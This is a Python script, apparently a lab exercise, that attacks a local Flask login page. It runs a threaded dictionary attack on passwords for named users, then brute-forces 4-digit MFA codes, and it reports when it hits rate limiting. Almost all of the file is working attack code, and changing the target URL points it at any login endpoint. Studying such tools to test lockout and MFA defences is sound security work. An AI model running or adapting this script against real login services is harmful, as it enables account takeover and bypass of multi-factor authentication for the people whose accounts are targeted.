import requests
import time
import random
import string
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed

# ================= CONFIGURATION =================

TARGET = "http://127.0.0.1:5000/login"   # Flask server login URL
DEFAULT_USERS = ["alice", "rabbit","goldship"]      # Default users if no username is specified
PASSWORD_FILE = "passwords.txt"          # Dictionary file for passwords
MFA_CODE_FILE = "mfa_codes.txt"          # Dictionary file for MFA codes (0001..9999)

# Password-attack settings
LIMIT_TRIES = 50                         # Max passwords to try per user (None = no limit)

# MFA-attack settings
MFA_LIMIT_TRIES = 50                     # Max MFA codes to try per user (None = no limit)

# Concurrency / performance
USE_THREADS = True                       # Use threads in attack phases
MAX_WORKERS = 5                          # Number of worker threads
DELAY = 0.0                              # Delay between sequential attempts (if USE_THREADS = False)


# ================= HELPER FUNCTIONS =================

def load_passwords(path: str) -> list[str]:
    """Load non-empty lines from the password dictionary file."""
    with open(path, encoding="utf-8") as f:
        return [line.strip() for line in f if line.strip()]


def load_mfa_codes(path: str) -> list[str]:
    """Load non-empty lines from the MFA code dictionary file."""
    with open(path, encoding="utf-8") as f:
        return [line.strip() for line in f if line.strip()]


def score_password(pwd: str) -> int:
    """
    Simple heuristic score for password candidates:
    longer + contains digit + starts uppercase + has punctuation -> higher score.
    This is only for demonstration/logging.
    """
    score = len(pwd)
    if any(c.isdigit() for c in pwd):
        score += 5
    if pwd and pwd[0].isupper():
        score += 2
    if any(c in string.punctuation for c in pwd):
        score += 5
    return score


def score_mfa_code(code: str) -> int:
    """
    Heuristic score for MFA codes.
    We prioritize:
      - all identical digits (1111, 2222, 9999)
      - ascending sequences (1234, 2345)
      - descending sequences (4321, 3210)
      - year-like patterns (19xx or 20xx)
      - some common/simple patterns (0001, 0009, 1111, 1234, 4321, 9999)
    """
    score = 0

    if not code.isdigit():
        return score

    # All digits are the same: 1111, 2222, ...
    if len(set(code)) == 1:
        score += 5

    # Ascending / descending sequences with wrap-around (mod 10)
    asc = True
    desc = True
    for i in range(1, len(code)):
        if int(code[i]) != (int(code[i - 1]) + 1) % 10:
            asc = False
        if int(code[i]) != (int(code[i - 1]) - 1) % 10:
            desc = False
    if asc:
        score += 4
    if desc:
        score += 4

    # Year-like: 19xx or 20xx
    if len(code) == 4 and (code.startswith("19") or code.startswith("20")):
        score += 3

    # Some simple well-known patterns
    if code in {"0001", "0009", "1111", "1234", "4321", "9999"}:
        score += 2

    return score


def http_login(username: str, password: str, mfa_code: str | None = None):
    """
    Send a POST /login request.
    If mfa_code is None, omit this field (simulating an attacker that does not know MFA yet).
    """
    data = {"username": username, "password": password}
    if mfa_code is not None:
        data["mfa_code"] = mfa_code

    try:
        resp = requests.post(TARGET, data=data)
        return resp.status_code, resp.text
    except Exception as e:
        return None, str(e)


# ================= ATTACK LOGIC =================

def attack_password_phase(username: str, passwords: list[str]):
    """
    Try to discover the correct password for `username`.
    Returns:
        (found_password, needs_mfa, attempts_done, total_time, blocked)
    """
    # Shuffle candidate list to simulate random guessing
    candidates = list(passwords)
    random.shuffle(candidates)

    if LIMIT_TRIES is not None and len(candidates) > LIMIT_TRIES:
        candidates = candidates[:LIMIT_TRIES]

    print(f"[+] Loaded {len(passwords)} candidate passwords.")
    print(f"[+] Prepared {len(candidates)} passwords to try (limit={LIMIT_TRIES}).")

    attempts_done = 0
    found_password = None
    needs_mfa = False
    blocked = False

    overall_start = time.perf_counter()

    def worker(pwd: str, idx: int):
        status, text = http_login(username, pwd, mfa_code=None)
        return idx, pwd, status, text

    if USE_THREADS and MAX_WORKERS > 1:
        print("[*] Running attacks in parallel threads...")
        attack_start = time.perf_counter()
        with ThreadPoolExecutor(max_workers=MAX_WORKERS) as executor:
            futures = {
                executor.submit(worker, pwd, i): i
                for i, pwd in enumerate(candidates, start=1)
            }

            for future in as_completed(futures):
                idx, pwd, status, text = future.result()
                attempts_done += 1
                elapsed = time.perf_counter() - attack_start
                sc = score_password(pwd)

                line = f"{idx:03d}. t={elapsed:7.4f}s | '{pwd}' (score={sc}) -> status={status}"
                end = ""

                if status == 200 and "Login successful" in text:
                    found_password = pwd
                    needs_mfa = False
                    line += " -> Password FOUND (no MFA required)"
                    end = "\n"
                    print(line, end=end)
                    break

                if status == 401 and "Invalid MFA code" in text:
                    found_password = pwd
                    needs_mfa = True
                    line += " -> Password correct, MFA required"
                    end = "\n"
                    print(line, end=end)
                    break

                if status == 429:
                    blocked = True
                    line += " -> Blocked by rate limiting / lockout policy"
                    end = "\n"
                    print(line, end=end)
                    break

                print(line)
    else:
        print("[*] Running attacks sequentially...")
        attack_start = time.perf_counter()
        for i, pwd in enumerate(candidates, start=1):
            status, text = http_login(username, pwd, mfa_code=None)
            attempts_done += 1
            elapsed = time.perf_counter() - attack_start
            sc = score_password(pwd)
            line = f"{i:03d}. t={elapsed:7.4f}s | '{pwd}' (score={sc}) -> status={status}"
            end = ""

            if status == 200 and "Login successful" in text:
                found_password = pwd
                needs_mfa = False
                line += " -> Password FOUND (no MFA required)"
                end = "\n"
                print(line, end=end)
                break

            if status == 401 and "Invalid MFA code" in text:
                found_password = pwd
                needs_mfa = True
                line += " -> Password correct, MFA required"
                end = "\n"
                print(line, end=end)
                break

            if status == 429:
                blocked = True
                line += " -> Blocked by rate limiting / lockout policy"
                end = "\n"
                print(line, end=end)
                break

            print(line)
            time.sleep(DELAY)

    overall_end = time.perf_counter()
    total_time = overall_end - overall_start
    return found_password, needs_mfa, attempts_done, total_time, blocked


def attack_mfa_phase(username: str, password: str, mfa_codes: list[str]):
    """
    After discovering the correct password (and seeing that MFA is required),
    try to brute-force the MFA code by scanning mfa_codes.txt from top to bottom.
    Returns:
        (found_code, attempts_done, total_time, blocked)
    """
    # Keep only numeric 4-digit codes, in the same order as in the file
    candidates = [c for c in mfa_codes if c.isdigit() and len(c) == 4]

    # Apply optional limit on how many codes to try
    if MFA_LIMIT_TRIES is not None and len(candidates) > MFA_LIMIT_TRIES:
        candidates = candidates[:MFA_LIMIT_TRIES]

    print(f"[+] Prepared {len(candidates)} MFA codes to try (limit={MFA_LIMIT_TRIES}).")

    attempts_done = 0
    found_code = None
    blocked = False

    overall_start = time.perf_counter()

    # Always run MFA attempts sequentially to preserve top-down order
    print("[*] Running MFA attacks sequentially (top-down from mfa_codes.txt)...")
    attack_start = time.perf_counter()

    for i, code in enumerate(candidates, start=1):
        status, text = http_login(username, password, mfa_code=code)
        attempts_done += 1
        elapsed = time.perf_counter() - attack_start

        line = f"{i:03d}. t={elapsed:7.4f}s | code='{code}' -> status={status}"
        end = ""

        if status == 200 and "Login successful" in text:
            found_code = code
            line += " -> MFA code FOUND"
            end = "\n"
            print(line, end=end)
            break

        if status == 429:
            blocked = True
            line += " -> Blocked by rate limiting / lockout policy"
            end = "\n"
            print(line, end=end)
            break

        print(line)
        time.sleep(DELAY)

    overall_end = time.perf_counter()
    total_time = overall_end - overall_start
    return found_code, attempts_done, total_time, blocked

def main():
    # Decide which users to attack
    if len(sys.argv) >= 2:
        target_users = [sys.argv[1]]
    else:
        target_users = DEFAULT_USERS

    # Load password dictionary
    try:
        passwords = load_passwords(PASSWORD_FILE)
    except Exception as e:
        print(f"[!] Error loading password file '{PASSWORD_FILE}': {e}")
        return

    # Load MFA codes dictionary
    try:
        mfa_codes = load_mfa_codes(MFA_CODE_FILE)
        print(f"[+] Loaded {len(mfa_codes)} MFA codes from '{MFA_CODE_FILE}'.")
    except Exception as e:
        print(f"[!] Error loading MFA code file '{MFA_CODE_FILE}': {e}")
        mfa_codes = []

    for username in target_users:
        print(f"\n=== ATTACKING USER: {username} ===")

        # ----- PASSWORD PHASE -----
        pw, needs_mfa, attempts, total_time, blocked = attack_password_phase(username, passwords)

        speed = attempts / total_time if attempts > 0 and total_time > 0 else 0.0

        print("\n=== SUMMARY (PASSWORD PHASE) ===")
        print(f"User          : {username}")
        print(f"Attempts done : {attempts}")
        print(f"Total time    : {total_time:.4f} s")
        print(f"Speed         : {speed:.2f} attempts/second")

        if blocked:
            print("[!] Attack stopped due to rate limiting / lockout policy.")
            continue
        elif pw is None:
            print("[!] Password not found in attempted list.")
            continue
        elif not needs_mfa:
            print(f"[+] Password FOUND for user '{username}': '{pw}' (no MFA required).")
            continue
        else:
            print(f"[+] Password correct for user '{username}': '{pw}', but MFA is required.")

        # ----- MFA PHASE -----
        if not mfa_codes:
            print("[!] No MFA codes loaded; cannot attack MFA.")
            continue

        print(f"\n[*] Starting MFA attack for user '{username}'...")
        code, attempts_mfa, total_time_mfa, blocked_mfa = attack_mfa_phase(username, pw, mfa_codes)

        speed_mfa = attempts_mfa / total_time_mfa if attempts_mfa > 0 and total_time_mfa > 0 else 0.0

        print("\n=== SUMMARY (MFA PHASE) ===")
        print(f"User          : {username}")
        print(f"Attempts done : {attempts_mfa}")
        print(f"Total time    : {total_time_mfa:.4f} s")
        print(f"Speed         : {speed_mfa:.2f} attempts/second")

        if blocked_mfa:
            print("[!] MFA attack stopped due to rate limiting / lockout policy.")
        elif code is None:
            print("[!] MFA code not found in attempted list.")
        else:
            print(f"[+] MFA code FOUND for user '{username}': '{code}'.")


if __name__ == "__main__":
    main()
